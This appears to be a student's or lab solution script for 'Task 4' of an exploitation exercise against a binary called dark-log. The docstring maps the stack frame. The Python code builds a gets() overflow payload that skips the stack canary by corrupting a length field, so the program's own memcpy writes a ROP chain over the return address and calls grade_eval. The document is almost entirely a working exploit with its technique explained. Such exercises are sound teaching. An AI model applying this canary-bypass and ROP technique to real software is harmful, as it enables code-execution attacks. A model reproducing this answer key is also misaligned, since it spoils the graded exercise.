#!/usr/bin/env python3
"""Task 4: build the payload for attack/dark-log (canary bypass).

input()'s frame (dark-log, sub $0x120):
    expression  rbp-0x120   (gets() overflow source)
    logMsg      rbp-0x0a0   (expression + 0x80)
    len         rbp-0x020   (expression + 0x100)
    pad[8]      rbp-0x01c
    canary      rbp-0x008   (checked before leave)
    saved rbp   rbp
    ret addr    rbp+0x008

The stack protector check would abort on any overwrite of the canary,
so the overflow stops at offset 279 (gets()'s terminating NUL lands
one byte before the canary).  Instead the overflow sets
len = 0xa8, and input()'s own memcpy(f.logMsg + f.len, f.expression, 128)
then writes expression[0..127] to rbp-0xa0+0xa8 = rbp+8:
    - the return address is replaced without ever touching the canary
    - expression[0..31] becomes a small ROP chain at rbp+8:
        pop rdi; ret   -> rdi = 4
        ret            -> stack alignment for grade_eval's printf
        grade_eval     -> prints "Hope A will be your grade!"

All addresses are non-PIE code addresses; no stack address is needed.
"""
import sys

POP_RDI = 0x4018A3    # pop rdi; ret (unaligned, tail of __libc_csu_init)
RET = 0x4018A4        # ret (alignment gadget)
GRADE_EVAL = 0x401677
LEN_SLOT = 0x100      # offset of f.len inside expression
CANARY_OFF = 0x118    # offset of the canary inside expression (untouched)

payload = b""
payload += POP_RDI.to_bytes(8, "little")     # [0..7]   -> new return address
payload += (4).to_bytes(8, "little")         # [8..15]  -> rdi
payload += RET.to_bytes(8, "little")         # [16..23] -> alignment ret
payload += GRADE_EVAL.to_bytes(8, "little")  # [24..31]
payload += b"A" * (LEN_SLOT - len(payload))  # fill expression + logMsg
payload += (0xA8).to_bytes(4, "little")      # len -> memcpy dest = rbp+8
payload += b"A" * (CANARY_OFF - 1 - len(payload))
assert len(payload) == CANARY_OFF - 1       # gets() NUL lands at 279 < 280

sys.stdout.buffer.write(payload + b"\n")
